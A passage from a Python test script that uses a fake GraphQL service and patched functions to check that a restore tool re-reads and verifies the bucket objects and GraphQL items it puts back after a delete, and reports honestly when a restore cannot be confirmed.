        len(r_raw["not_restored"]) == 1 and "bytes are not the copy" in r_raw["not_restored"][0]["why"], str(r_raw))
    C.read_back_diff = lambda kept, now: ([], [])
    _rb_line(24, JSON0); r_cut = _rb_undo(24, JSON0)
    chk("putback_verifies_cloud control: the rule cut out, the same wrong copy is counted as back (the check can fail)",
        not r_cut["not_restored"] and r_cut.get("cloud") == 1, str(r_cut))
    C.read_back_diff = real_diff
    # a bucket's children: each is read again after its PUT
    WRONG[0] = False
    store, C.own_request = _rb_world()
    os.makedirs(C.P("kept"), exist_ok=True)
    open(C.P("kept", "rbc.c0.body"), "wb").write(b'{"name":"eight"}')
    kc = {"id": "rbc", "t": time.time() - 3600, "kept": {"children": [{"path": "/bk/o1", "i": 0, "rid": "rbc"}]}}
    cc = {"method": "DELETE", "scheme": "https", "host": "api.example.test", "path": "/bk", "query": "", "body_b64": ""}
    sw_ = C.Swap(C.load_keys(), "api.example.test")
    pc = C.put_children(C.cfg(), cc, kc, sw_)
    WRONG[0] = True
    store, C.own_request = _rb_world()
    pw = C.put_children(C.cfg(), cc, kc, sw_)
    chk("putback_verifies_cloud: a bucket's child that is stored wrong is not counted as written back, and is named",
        pc[:2] == (1, 0) and not pc[2] and pw[0] == 0 and len(pw[2]) == 1 and "different from the copy" in pw[2][0], "%s | %s" % (pc, pw))
finally:
    C.own_request = real_own
    C.read_back_diff = real_diff
    WRONG[0] = False
# --- 16 Nov (second pass): GraphQL is read again after each restore mutation (cloud.gql_reread).  REAL: cloud.gql_find,
# gql_take, gql_restore, gql_reread, the introspection reading, the comparison.  STAND-IN: the HTTP layer under gql_post
# (the fake service is a Python object answering queries, not a socket behind TLS), and the service itself.
INTRO_FAKE = {"queryType": {"name": "Query"}, "mutationType": {"name": "Mutation"}, "types": [
    {"kind": "OBJECT", "name": "Query", "fields": [{"name": "item", "args": [{"name": "id", "type": {"kind": "NON_NULL", "name": None, "ofType": {"kind": "SCALAR", "name": "ID"}}}],
                                                    "type": {"kind": "OBJECT", "name": "Item", "ofType": None}}], "inputFields": None},
    {"kind": "OBJECT", "name": "Mutation", "fields": [
        {"name": "deleteItem", "args": [{"name": "id", "type": {"kind": "NON_NULL", "name": None, "ofType": {"kind": "SCALAR", "name": "ID"}}}],
         "type": {"kind": "OBJECT", "name": "Done", "ofType": None}},
        {"name": "createItem", "args": [{"name": "name", "type": {"kind": "SCALAR", "name": "String", "ofType": None}},
                                        {"name": "qty", "type": {"kind": "SCALAR", "name": "Int", "ofType": None}}],
         "type": {"kind": "OBJECT", "name": "Item", "ofType": None}}], "inputFields": None},
    {"kind": "OBJECT", "name": "Done", "fields": [{"name": "ok", "args": [], "type": {"kind": "SCALAR", "name": "Boolean", "ofType": None}}], "inputFields": None},
    {"kind": "OBJECT", "name": "Item", "fields": [{"name": f, "args": [], "type": {"kind": "SCALAR", "name": t, "ofType": None}}
                                                  for f, t in (("id", "ID"), ("name", "String"), ("qty", "Int"), ("updatedAt", "String"))], "inputFields": None}]}
class FakeGQL:
    """mode: right | wrong (stores another name, answers as if nothing is wrong) | noread (no query by id works) |
    newid (makes it again under a new id)"""
    def __init__(self, mode):
        self.mode, self.store, self.reads = mode, {"5": {"id": "5", "name": "five", "qty": 5, "updatedAt": "T0"}}, 0
    def __call__(self, c, call, sw, query, variables=None):
        if query == C.INTRO:
            return {"__schema": INTRO_FAKE}
        if query.startswith("query"):
            self.reads += 1
            if self.mode == "noread":
                raise ValueError("answered 200: Cannot query field item")
            return {"item": self.store.get(re.search(r'item\(id:"([^"]*)"\)', query).group(1))}
        if "deleteItem" in query:
            self.store.pop(str(variables["id"]), None)
            return {"deleteItem": {"ok": True}}
        i = "9" if self.mode == "newid" else "5"
        self.store[i] = {"id": i, "name": variables["name"].upper() if self.mode == "wrong" else variables["name"],
                         "qty": variables["qty"], "updatedAt": "T1"}
        return {"createItem": {"__typename": "Item", "id": i}}
import re
def _gql_run(mode, take_mode=None):
    f = FakeGQL(take_mode or mode)
    real = C.gql_post
    C.gql_post = f
    C._SCHEMAS.clear()
    try:
        call = {"method": "POST", "scheme": "https", "host": "api.example.test", "path": "/graphql", "query": "",
                "body": json.dumps({"query": "mutation($id: ID!){ deleteItem(id: $id){ ok } }", "variables": {"id": "5"}}).encode()}
        sw_ = C.Swap(C.load_keys(), "api.example.test")
        tg = C.gql_find(C.cfg(), call, sw_)
        rec = {"targets": tg}
        kept, why = C.gql_take(C.cfg(), call, rec, sw_, "gq%s" % mode)
        f.mode = mode
        body = open(C.P("kept", "gq%s.body" % mode), "rb").read()
        f.store.pop("5", None)                        # the delete, as the service did it
        return C.gql_restore(C.cfg(), call, {"t": time.time() - 60}, sw_, body), f, kept
    finally:
        C.gql_post = real
(d_ok, b_ok), f_ok, k_ok = _gql_run("right")
chk("putback_verifies_graphql control-clean: a delete put back, read again, same fields (updatedAt set by the service is skipped and said): done, nothing bad",
    k_ok and len(d_ok) == 1 and not b_ok and f_ok.reads == 2 and "read again: every field it put back is the same" in d_ok[0]
    and "updatedAt" in d_ok[0] and "not compared" in d_ok[0], "%s | %s | reads %d" % (d_ok, b_ok, f_ok.reads))
(d_w, b_w), f_w, _ = _gql_run("wrong")
chk("putback_verifies_graphql: the service stored another name and its answer said nothing: not back, named, nothing counted as done",
    not d_w and len(b_w) == 1 and "different from the copy" in b_w[0] and "name" in b_w[0], "%s | %s" % (d_w, b_w))
(d_n, b_n), f_n, _ = _gql_run("newid")
chk("putback_verifies_graphql: made again under a new id, it is read again by the NEW id and found the same: done, with the new-id sentence",
    len(d_n) == 1 and not b_n and "new id, 9" in d_n[0] and "read again" in d_n[0], "%s | %s" % (d_n, b_n))
real_diff2 = C.read_back_diff
C.read_back_diff = lambda kept, now: ([], [])
(d_c, b_c), _, _ = _gql_run("wrong")
C.read_back_diff = real_diff2
chk("putback_verifies_graphql control: with the second read's comparison cut out, the same wrong value comes back ok:true (the check can fail)",
    len(d_c) == 1 and not b_c, "%s | %s" % (d_c, b_c))
(d_u, b_u), f_u, k_u = _gql_run("noread", take_mode="right")
chk("graphql_unreadable_says_sent_not_back: the service gives no read after the restore: the item says \"sent back; the service didn't let us check\", is in bad (ok:false), never in done",
    not d_u and len(b_u) == 1 and b_u[0].endswith("sent back; the service didn't let us check") and "are back" not in b_u[0], "%s | %s" % (d_u, b_u))
okk, said = None, None
real_gr = C.gql_restore
C.gql_restore = lambda *a, **k: (d_u, b_u)
try:
    kk = {"id": "gqU", "call": {"method": "POST", "scheme": "https", "host": "api.example.test", "path": "/graphql", "query": "", "body_b64": ""},
          "recipe": {"source": "graphql"}, "kept": {"present": True}}
    with open(C.P("kept", "gqU.body"), "wb") as fh:
        fh.write(b"[]")
    okk, said = C.restore(kk)
finally:
    C.gql_restore = real_gr
chk("graphql_unreadable_says_sent_not_back: restore() answers ok:false with those words (the room has no \"They are back.\" to say)",
    okk is False and "sent back; the service didn't let us check" in said, "%s %s" % (okk, said))
# found on a real Wiki.js (night-lin, 22 Nov): the go-back's "Could not put back" line said the address twice
# ("POST http://h/graphql  POST http://h/graphql: pages create sent back; ...") because restore()'s words for a GraphQL/SQL
# call start with it and the line's path column shows it too.
rp_u = {"steps": [], "not_restored": []}
C.gql_restore = lambda *a, **k: (d_u, b_u)
try:
    ku = dict(kk, **{"class": "destructive", "t": time.time() - 60, "call": {x: v for x, v in kk["call"].items() if x != "body"}})
    C.save_json(C.P("kept", "gqU.json"), ku)
    C.undo({"ref": "gqU", "path": "POST https://api.example.test/graphql"}, rp_u)
finally:
    C.gql_restore = real_gr
nr_u = rp_u["not_restored"]
chk("graphql_not_back_line_names_the_address_once: the \"Could not put back\" line has the address in its path column and not again in its words",
    len(nr_u) == 1 and nr_u[0]["path"] == "POST https://api.example.test/graphql" and "POST" not in nr_u[0]["why"]
    and "api.example.test" not in nr_u[0]["why"] and nr_u[0]["why"].endswith("sent back; the service didn't let us check"), str(rp_u))
print("%d ok, %d FAIL" % (ok, bad))
